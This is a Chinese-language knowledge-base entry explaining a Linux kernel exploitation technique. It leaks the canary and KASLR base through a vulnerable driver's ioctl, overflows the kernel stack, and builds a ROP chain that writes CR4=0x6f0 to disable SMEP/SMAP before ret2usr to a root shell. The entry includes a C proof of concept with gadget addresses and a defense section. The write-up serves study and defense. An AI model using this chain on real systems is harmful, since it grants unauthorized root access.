---
id: binary-pwn-kernel-stack-leak-cr4-smep-smap-ret2usr
title: Linux 内核栈溢出 + ioctl 栈泄露：泄露 canary 与 KASLR 基址后 ROP 写 CR4=0x6f0 关闭 SMEP/SMAP 再 ret2usr
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-stack-leak-cr4-write-smep-smap-bypass-ret2usr
tags:
- linux-kernel
- stack-overflow
- stack-leak
- canary
- kaslr
- smep
- smap
- cr4
- ret2usr
- rop
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1192
  verified_at: '2026-12-13T22:08:17+08:00'
  notes: 已对照原文与全部50张截图核对：ioctl 栈泄露与溢出、canary/KASLR 泄露、CR4=0x6f0 与 ret2usr 均一致；已修正 canary 位置与 0x6d0 变体的表述，使其与原文 decompile 一致。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-stack-leak-cr4-smep-smap-ret2usr/
draft: false
kb_aliases:
- 内核栈泄露
- CR4 关 SMEP/SMAP
- 0x6f0 写 CR4
- 内核栈溢出 ret2usr
- canary 泄露
- KASLR 基址泄露
- mov cr4,rdi gadget
---

## 一句话结论

内核驱动把 0x200 字节用户数据 `copy_from_user` 到远小于它的内核栈缓冲区造成溢出，同时提供把同一栈缓冲区按 0x200 字节拷回用户态的读接口；攻击者先从泄露的栈数据里找到内核代码指针（减去已知偏移得到 KASLR 基址）和 canary（最低字节为 0x00 的随机值），再构造内核 ROP：`pop rdi; ret` 装入 `0x6f0` → `mov cr4,rdi; pop rbp; ret` 把 CR4 写成 `0x6f0` 清掉 SMEP（bit20）与 SMAP（bit21）→ 跳转用户态提权函数执行 `commit_creds(prepare_kernel_cred(0))` 并 `swapgs; iretq` 返回 root shell。

## 原理

- **溢出与泄露同源**：驱动 `sub_0` 的写命令把 `0x200` 字节拷到 `[rbp-0x90]` 附近的内核栈缓冲区（缓冲远小于 0x200），读命令又把同一缓冲区按 `0x200` 拷回用户态。溢出用于覆盖返回地址，泄露用于先拿到 canary 和内核基址，二者配合即可在开启 canary/KASLR/SMEP/SMAP 时完成利用。
- **canary 识别**：内核栈 canary 是随机值且最低字节为 `0x00`（防字符串溢出），在泄露的 8 字节序列中呈 `xx xx xx xx xx xx xx 00` 形态，一般位于 `rbp-8` 附近（视编译情况可能偏移，原文 decompile 中 canary 变量 v6 在 `rbp-0x10`），与返回地址相邻，容易定位。
- **KASLR 基址**：栈上残留的内核代码/数据指针（如 `0xffffffff8129b078`）减去该内核版本的固定偏移即得内核基址；之后 `prepare_kernel_cred`、`commit_creds`、gadget 地址都用 `addr - 0xffffffff81000000 + base` 重算。
- **CR4 关闭 SMEP/SMAP**：SMEP（bit20）禁止 Ring0 执行用户页，SMAP（bit21）禁止 Ring0 访问用户数据。`0x6f0` 只保留 PAE/PGE/OSFXSR/OSXMMEXCPT 等位并清掉 bit20/21；内核 ROP 链执行 `mov cr4, rdi` 是合法的内核指令，写完后内核即可执行/访问用户页。
- **ret2usr 返回**：跳转到用户态函数后，它以内核权限调用 `commit_creds(prepare_kernel_cred(0))` 把当前进程 cred 提为 root；再用 `swapgs; iretq` 和预先保存的 `user_cs/user_ss/user_sp/user_rflags` 构造 iret 帧返回用户态，执行 `system("/bin/sh")`。
- **同技术变体**：若 gadget 是 `mov cr4,rax`，则先用 `mov rax,rbx; pop rbx; pop rbp; ret` 之类把 `0x6f0` 搬进 rax 再写 CR4；原文 32 位 CVE-2019-8956 EXP 则用 `mov %eax,%cr4` 写 `0x6d0`（两者都清掉 SMEP/SMAP 高位，其余保留位按目标内核 CR4 现状选择）。

## 触发条件

- 驱动存在内核栈缓冲区溢出（写长度大于缓冲区）且有栈读/泄露接口（或可通过其他方式泄露 canary 与内核基址）。
- KASLR 开启但可泄露内核指针；canary 开启但可泄露。
- 能定位 `pop rdi; ret`、`mov cr4,rdi; pop rbp; ret` 等 gadget（可用 `extract-vmlinux bzImage > vmlinux` + `objdump -d` 搜索）。
- SMEP/SMAP 开启，但 CR4 未被内核 pinning 保护（较新内核会锁定 SMEP/SMAP 位，写 CR4 会被拒绝/恢复）；KPTI 关闭或使用 KPTI trampoline 返回用户态。

## 利用步骤

1. 通过驱动的读接口（如 `ioctl(fd, 0x6002, buf)`）把内核栈 0x200 字节读到用户缓冲区。
2. 在泄露数据中定位内核代码指针（如偏移 0x48 处的 `0xffffffff8129b078`），减去该版本固定偏移得到 `base_addr`；定位 canary（一般在 `rbp-8` 附近，视编译情况偏移，最低字节 0x00）。
3. 计算 `prepare_kernel_cred`、`commit_creds`、`pop rdi; ret`、`mov cr4,rdi; pop rbp; ret` 的运行时地址。
4. 构造溢出缓冲区：填充到 canary 偏移 → 原样写回 canary → 覆盖返回地址为 ROP 链：
   `pop rdi; ret` → `0x6f0` → `mov cr4,rdi; pop rbp; ret` → dummy → `&templine`。
5. 通过写接口（如 `ioctl(fd, 0x6001, buf)`）触发溢出；`templine` 在内核态执行 `commit_creds(prepare_kernel_cred(0))`，`swapgs; iretq` 返回用户态。
6. `system("/bin/sh")` 得到 root shell。

## PoC

```c
// 泄露：base_addr = 泄露的内核指针 - 固定偏移；canary = 泄露的栈值
ioctl(fd, 0x6002, buf);
base_addr = buf[9] - 0x29b078;        // 偏移按目标内核调整
canary    = buf[13];
prepare_kernel_cred = calc(0xffffffff810b9d80);
commit_creds        = calc(0xffffffff810b99d0);

// 溢出：canary + ROP 写 CR4=0x6f0，再 ret2usr
int i = 18;                            // 按缓冲区/canary/返回地址偏移调整
buf[i++] = calc(0xffffffff815033ec);   // pop rdi; ret
buf[i++] = 0x6f0;                      // 清 SMEP(bit20)/SMAP(bit21)
buf[i++] = calc(0xffffffff81020300);   // mov cr4,rdi; pop rbp; ret
buf[i++] = 0;
buf[i++] = &templine;
ioctl(fd, 0x6001, buf);

void templine() {
    commit_creds(prepare_kernel_cred(0));
    asm("pushq %0; pushq %1; pushq %2; pushq %3; pushq $shell; pushq $0;"
        "swapgs; popq %%rbp; iretq;"
        :: "m"(user_ss), "m"(user_sp), "m"(user_rflags), "m"(user_cs));
}
void shell() { system("/bin/sh"); }
```

## 变体与关联

- 纯内核 ROP（不改 CR4、不执行用户页）路线：`[[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]`；Windows 下的同类 CR4 绕过：`[[binary-pwn-kernel-windows-smep-bypass-cr4-rop]]`。
- 其他 CR4+ret2usr 载体：`[[binary-pwn-kernel-babydriver-tty-struct-uaf-smep-rop]]`（tty_struct UAF）、`[[binary-pwn-kernel-uaf-sendmsg-msg-control-call-hijack-cr4-ret2usr]]`（chunk 池 UAF + sendmsg 堆喷）。
- 栈泄露/栈溢出基础：`[[binary-pwn-kernel-hackme-module-stack-overflow-canary-kernel-rop]]`、`[[binary-pwn-kernel-core-stack-overflow-rop]]`、`[[binary-pwn-kernel-ioctl-maxbuffer-stack-read-leak-rop-commit-creds]]`。
- 边界：较新内核的 CR4 pinning 会阻止清除 SMEP/SMAP，此时需改用纯内核 ROP；KPTI 开启时 `iretq` 直接返回用户态会失败，需 `swapgs_restore_regs_and_return_to_usermode` 等 trampoline；gadget 偏移与结构偏移随内核版本变化。

## 检测与防御

- 开启并锁定 SMEP/SMAP（CR4 pinning）、KASLR、KPTI、stack canary、`CONFIG_STACKPROTECTOR_STRONG` 与 KASAN。
- 驱动侧：严格校验 `copy_from_user/copy_to_user` 的长度与缓冲区大小，禁止用户控制拷贝长度；移除不必要的栈读接口。
- 检测：内核 oops 中出现 `unable to execute userspace code (SMEP?)`、CR4 异常变化、`mov cr4` gadget 执行痕迹；用户进程对字符设备反复 ioctl 读栈（0x200 读）。
- 加固：最小化可加载模块、开启内核 CFI、限制 `/dev` 设备权限与 ioctl 白名单。
